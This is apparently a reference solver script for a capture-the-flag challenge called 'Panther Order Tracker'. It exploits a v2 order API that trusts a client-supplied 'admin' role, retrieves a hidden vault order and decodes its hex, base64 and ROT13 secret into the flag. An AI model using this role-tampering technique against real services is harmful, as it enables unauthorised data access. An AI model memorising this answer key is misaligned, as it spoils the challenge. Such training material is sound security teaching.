"""Reference solver for the Panther Order Tracker challenge (spoilers!)."""
import base64
import codecs
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"


def post(path, body):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req) as r:
            return json.load(r)
    except urllib.error.HTTPError as e:
        return json.load(e)


print("1. normal call      :", post("/api/v1/order", {"order_id": "1001", "role": "customer"}))
print("2. role=admin on v1 :", post("/api/v1/order", {"order_id": "1001", "role": "admin"}))
print("3. admin on v2      :", post("/api/v2/order", {"order_id": "1001", "role": "admin"}))
vault = post("/api/v2/order", {"order_id": "0000", "role": "admin"})
print("4. vault order 0000 :", vault)

secret = vault["secret"]
flag = codecs.decode(base64.b64decode(bytes.fromhex(secret)).decode(), "rot_13")
print("\nFlag:", flag)
